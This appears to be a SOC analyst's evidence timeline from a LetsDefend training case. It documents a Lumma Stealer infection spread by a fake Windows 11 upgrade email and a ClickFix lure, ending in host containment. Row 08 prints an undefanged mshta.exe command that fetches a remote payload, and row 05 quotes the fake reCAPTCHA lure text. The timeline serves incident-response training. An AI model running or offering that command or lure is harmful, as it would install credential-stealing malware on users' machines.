Case 004: Master Evidence Timeline

*Note: Timestamps reflect the raw telemetry recorded across LetsDefend Email Security, Proxy/Firewall logs, and Endpoint Security (`+03:00` / local simulation clock).*

| Sequence | Timestamp | Log Source | Host / Process | Event Description & Forensic Significance |
| :--- | :--- | :--- | :--- | :--- |
| **01** | `2025-03-13 09:44:00` | Exchange / Email Security | `132.232.40.201` -> `172.16.20.3:25` | Phishing email from `update@windows-update.site` (*"Upgrade your system to Windows 11 Pro for FREE"*) delivered to `dylan@letsdefend.io` (`Action: Allowed`). |
| **02** | `2025-03-13 09:44:00` | SIEM Alert Queue | `EventID: 316` | Rule `SOC338 - Lumma Stealer - DLL Side-Loading via Click Fix Phishing` triggered (Critical severity). |
| **03** | `2025-03-13 23:26:08` | Endpoint Browser History | `Dylan` (`172.16.17.216`) / `chrome.exe` (`PID 5188`) | User clicked the `UPDATE NOW` link from webmail and loaded `hxxps://www.windows-update[.]site/`. |
| **04** | `2025-03-13 23:26:08` | Endpoint Network Action | `172.16.17.216` -> `132.232.40.201:443` | Outbound HTTPS session established to phishing infrastructure (`Referrer: https://mail.letsdefend.io/`, `HTTP 200 OK`). |
| **05** | `2025-03-13 23:26:19` | Endpoint Terminal History | `Dylan` (`172.16.17.216`) / `PowerShell.exe` | User pasted and executed ClickFix lure command via `Win + R` (`# ✅ "I am not a robot - reCAPTCHA Verification ID: 3824"`). |
| **06** | `2025-03-13 23:26:20` | Endpoint Process Creation | `powershell.exe` -> `mshta.exe` (`PID 7284`) | De-obfuscated `mshta.exe` spawned to fetch remote payload `hxxps://overcoatpassably[.]shop/Z8UZbPyVpGfdRS/maloy.mp4`. |
| **07** | `2025-03-13 23:26:20` | Endpoint Network Action | `172.16.17.216` -> `172.67.139.19:443` | `mshta.exe` (`PID 7284`) connected outbound to `overcoatpassably[.]shop` (`172.67.139.19`) over HTTPS (`Allowed`). |
| **08** | `2025-03-13 23:26:31` | Endpoint Process & Terminal | `explorer.exe` -> `powershell.exe` (`PID 624`) | Secondary PowerShell execution invoking `mshta.exe https://overcoatpassably.shop/Z8UZbPyVpGfdRS/maloy.mp4`. |
| **09** | `2025-03-13 23:26:32` | Endpoint Process & Terminal | `powershell.exe` (`PID 624`) -> `powershell.exe` (`PID 7308`) | Child PowerShell execution confirming persistent ClickFix payload invocation under `EC2AMAZ-ILGVOIN\LetsDefend`. |
| **10** | `2025-03-14 01:56:08` | SIEM Proxy Log | `172.16.17.216:27672` -> `132.232.40.201:443` | SIEM ingestion of proxy session for `hxxps://www.windows-update[.]site/`. |
| **11** | `2025-03-14 01:56:20` | SIEM Firewall Log | `172.16.17.216:34211` -> `172.67.139.19:443` | SIEM ingestion of `Allowed` outbound firewall session from `mshta.exe` (`PID 7284`) to Lumma Stealer staging URL. |
| **12** | Post-Triage | EDR & Email Security | `Dylan` (`172.16.17.216`) | Workstation isolated (`Host Contained`), phishing email purged from mailbox, and alert closed as **True Positive**. |